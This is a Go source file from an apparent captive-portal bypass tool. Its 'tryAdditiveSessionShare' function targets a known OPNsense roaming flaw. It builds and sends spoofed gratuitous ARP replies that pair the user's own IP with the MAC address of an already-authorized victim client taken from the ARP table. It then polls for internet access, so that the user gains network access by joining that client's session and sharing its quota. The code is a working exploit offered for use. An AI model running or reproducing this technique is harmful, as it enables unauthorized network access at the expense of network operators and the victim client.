// Copyright (C) 2026 Mikko Parkkola. All rights reserved.
// Licensed under AGPL-3.0. See LICENSE file.

package bypass

import (
	"fmt"
	"net"
	"strings"
	"time"

	"github.com/MikkoParkkola/nowifi/internal/platform"
)

// sendAdditiveARPObservation emits a small number of ARP replies whose payload
// associates our existing, unique IPv4 address with an already-authorized MAC.
// It deliberately does not change our interface MAC/IP or answer for the
// victim's address. The Ethernet source remains our real MAC.
var sendAdditiveARPObservation = sendAdditiveARPObservationOS

var waitForAdditiveSession = func() bool {
	deadline := time.Now().Add(65 * time.Second)
	for time.Now().Before(deadline) {
		if HasInternet() {
			return true
		}
		time.Sleep(5 * time.Second)
	}
	return false
}

func interfaceIPv4(iface *net.Interface) net.IP {
	addresses, err := iface.Addrs()
	if err != nil {
		return nil
	}
	for _, address := range addresses {
		var ip net.IP
		switch value := address.(type) {
		case *net.IPNet:
			ip = value.IP
		case *net.IPAddr:
			ip = value.IP
		}
		if ipv4 := ip.To4(); ipv4 != nil && !ipv4.IsLoopback() {
			return ipv4
		}
	}
	return nil
}

// buildAdditiveARPPacket creates a gratuitous ARP reply. Our Ethernet address
// stays in the outer header; only the observed ARP sender hardware address is
// the authorized client's. Our IP is never the victim's IP.
func buildAdditiveARPPacket(ownIP net.IP, ownMAC, victimMAC, gatewayMAC net.HardwareAddr) ([]byte, error) {
	ipv4 := ownIP.To4()
	if ipv4 == nil || len(ownMAC) != 6 || len(victimMAC) != 6 || len(gatewayMAC) != 6 {
		return nil, fmt.Errorf("invalid additive ARP addressing")
	}
	packet := make([]byte, 42)
	copy(packet[0:6], []byte{0xff, 0xff, 0xff, 0xff, 0xff, 0xff})
	copy(packet[6:12], ownMAC)
	packet[12], packet[13] = 0x08, 0x06
	packet[14], packet[15] = 0x00, 0x01
	packet[16], packet[17] = 0x08, 0x00
	packet[18], packet[19], packet[20], packet[21] = 6, 4, 0x00, 0x02
	copy(packet[22:28], victimMAC)
	copy(packet[28:32], ipv4)
	copy(packet[32:38], gatewayMAC)
	copy(packet[38:42], ipv4)
	return packet, nil
}

func gatewayMACFor(iface string, gateway string, entries []platform.ArpEntry) net.HardwareAddr {
	for _, entry := range entries {
		if entry.Interface == iface && entry.IP == gateway {
			mac, _ := net.ParseMAC(entry.MAC)
			return mac
		}
	}
	return nil
}

// tryAdditiveSessionShare targets the additive OPNsense roaming behavior
// fixed by GHSA-864r-q4j5-5mjq. It is intentionally fingerprint-gated: a
// generic ARP spoof is not a safe default on other portal implementations.
func tryAdditiveSessionShare(config *Config, plat PlatformOps) Result {
	if config == nil || !strings.Contains(strings.ToLower(config.PortalVendor), "opnsense") {
		return Result{Method: AdditiveSessionShare, Success: false, Details: "No OPNsense roaming target identified"}
	}
	iface, err := net.InterfaceByName(config.Interface)
	if err != nil {
		return Result{Method: AdditiveSessionShare, Success: false, Details: fmt.Sprintf("Interface unavailable: %v", err)}
	}
	ownIP := interfaceIPv4(iface)
	if ownIP == nil || len(iface.HardwareAddr) != 6 {
		return Result{Method: AdditiveSessionShare, Success: false, Details: "A unique interface IPv4 and hardware address are required"}
	}

	entries := plat.GetArpTable()
	gatewayMAC := gatewayMACFor(config.Interface, plat.GetGateway(config.Interface), entries)
	if len(gatewayMAC) != 6 {
		return Result{Method: AdditiveSessionShare, Success: false, Details: "Gateway hardware address unavailable"}
	}

	attempted := 0
	for _, entry := range entries {
		if attempted >= 3 {
			break
		}
		if entry.Interface != config.Interface || entry.IP == plat.GetGateway(config.Interface) {
			continue
		}
		victimMAC, err := net.ParseMAC(entry.MAC)
		if err != nil || len(victimMAC) != 6 || victimMAC.String() == iface.HardwareAddr.String() {
			continue
		}
		if err := sendAdditiveARPObservation(config.Interface, ownIP, iface.HardwareAddr, victimMAC, gatewayMAC); err != nil {
			continue
		}
		attempted++
		if waitForAdditiveSession() {
			return successResult(AdditiveSessionShare,
				"Your unique IP was added to an existing OPNsense roaming session; no victim IP or interface identity was cloned",
				withImpact("Shared session and possible shared quota/accounting; the other client remains connected"))
		}
	}
	if attempted == 0 {
		return Result{Method: AdditiveSessionShare, Success: false, Details: "No usable authorized-client observations or raw ARP capability"}
	}
	return Result{Method: AdditiveSessionShare, Success: false, Details: "OPNsense did not add this IP to an authorized roaming session (patched, roaming disabled, or unsupported version)"}
}
